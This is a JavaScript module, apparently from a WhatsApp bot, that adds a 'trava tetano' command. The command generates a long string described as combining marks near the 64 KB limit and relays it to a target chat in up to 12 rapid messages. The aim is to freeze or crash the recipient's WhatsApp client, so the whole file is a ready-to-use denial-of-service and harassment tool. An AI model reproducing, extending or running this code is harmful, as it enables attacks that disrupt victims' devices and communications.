import { PREFIX, BOT_NAME } from "../../../config.js";
import { executarTrava, numero, bombaVariada } from "../../../utils/travaLib.js";
import { novoId, sleep } from "../../../utils/travaLib.js";

const mod = {
  slug: "tetano",
  nome: "tétano",
  async run(sock, jid, opts = {}) {
    const n = Math.min(numero(opts, "n", 32000), 32000);
    const chunks = Math.min(numero(opts, "chunks", 5), 12);
    const texto = bombaVariada(n);

    for (let i = 0; i < chunks; i++) {
      await sock.relayMessage(
        jid,
        {
          extendedTextMessage: {
            text: `🦠 ${BOT_NAME} ${i}\n${texto}`,
          },
        },
        { messageId: novoId() }
      );
      if (i < chunks - 1) await sleep(300);
    }
  },
};

export default {
  name: "tetano",
  description: "Marcas combinantes no teto de 64 KB, em série.",
  commands: ["tetano", "trava-tetano"],
  usage: `${PREFIX}trava tetano --n 32000 --chunks 5`,
  handle: (ctx) => executarTrava(ctx, mod),
};